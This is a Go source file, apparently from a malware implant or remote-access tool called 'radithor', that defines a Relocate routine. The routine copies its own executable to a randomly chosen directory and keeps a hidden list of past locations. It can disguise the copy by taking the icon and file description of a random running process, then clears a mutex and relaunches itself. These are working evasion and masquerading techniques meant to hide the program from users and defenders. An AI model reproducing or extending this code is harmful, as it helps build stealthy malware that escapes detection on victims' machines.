package core_funcs

import (
	"os"
	"path/filepath"
	"shared/config"
	"strconv"
	"strings"

	"radithor/core"
	"radithor/funcs"
	"radithor/store"
	"radithor/utils"

	"github.com/horobimasu/gotils"
)

const _RELOCATION_DATA_FILE_NAME = "relocate"

func Relocate(path string, relocatedTo *string, triggerRelocation <-chan struct{}) error {
	if path == "" {
		var rootPath string

		if store.IsElevated {
			rootPath = filepath.VolumeName(store.ExecPath)
		} else {
			rootPath = "~"
		}

		pastRelocations, err := getRelocationsList()
		if err != nil {
			return err
		}

		path, err = utils.GetRandomDir(rootPath, 4, 20, pastRelocations)
		if err != nil {
			return err
		}
	}

	updateRelocationsList(path)

	newPath := filepath.Join(path, filepath.Base(store.ExecPath))

	err := utils.CopyFile(store.ExecPath, newPath)
	if err != nil {
		return err
	}

	if config.GetConfigAny[bool](store.RANDOMIZE_NAME_ON_RELOCATION) {
		randomProc, err := utils.GetRandomRunningProc()
		if err != nil {
			core.LogWarning("[Relocate] failed to get random proc - %v", err)
			goto afterImpersonateRandomProc
		}

		randomProcPath, err := utils.GetProcFullPathFromPid(randomProc.Pid)
		if err != nil {
			core.LogWarning("[Relocate] failed to get path of random proc - %v", err)
			goto afterImpersonateRandomProc
		}

		core.LogInfo("[Relocate] impersonating random proc: %s", randomProcPath)

		err = funcs.SetExeFileFileIconFromExeFile(newPath, randomProcPath)
		if err != nil {
			core.LogWarning("[Relocate] failed to change icon - %v", err)
		}

		err = funcs.SetExeFileFileDescriptionFromExeFile(newPath, randomProcPath)
		if err != nil {
			core.LogWarning("[Relocate] failed to change description - %v", err)
		}
	}

afterImpersonateRandomProc:
	err = core.RemoveMutex()
	if err != nil {
		core.LogWarning("[Relocate] failed to remove mutex - %v", err)
	}

	*relocatedTo = newPath

	go func() {
		<-triggerRelocation

		core.LogInfo("[Relocate] moving from %q to %q", store.ExecPath, newPath)

		core.LogInfo(
			"[Relocate] launching new file... %q [%q %d]",
			newPath,
			store.ExecPath,
			os.Getpid(),
		)

		gotils.RunProgram(newPath, store.ExecPath, strconv.Itoa(os.Getpid()))
	}()

	return nil
}

func getRelocationsList() ([]string, error) {
	file, err := core.GetOrCreateDiskFile(_RELOCATION_DATA_FILE_NAME)
	if err != nil {
		return nil, err
	}

	var relocations []string

	err = file.WithData(func(data []byte) error {
		relocations = strings.Split(string(data), "\n")
		return nil
	})

	if err != nil {
		return nil, err
	}

	return relocations, nil
}

// todo, if the list is more than 17 lines, remove 12 random lines from the top, keep the 7 most recent ones
func updateRelocationsList(newPath string) error {
	file, err := core.GetOrCreateDiskFile(_RELOCATION_DATA_FILE_NAME)
	if err != nil {
		return err
	}

	return file.AppendDataAndSave([]byte("\n" + newPath))
}
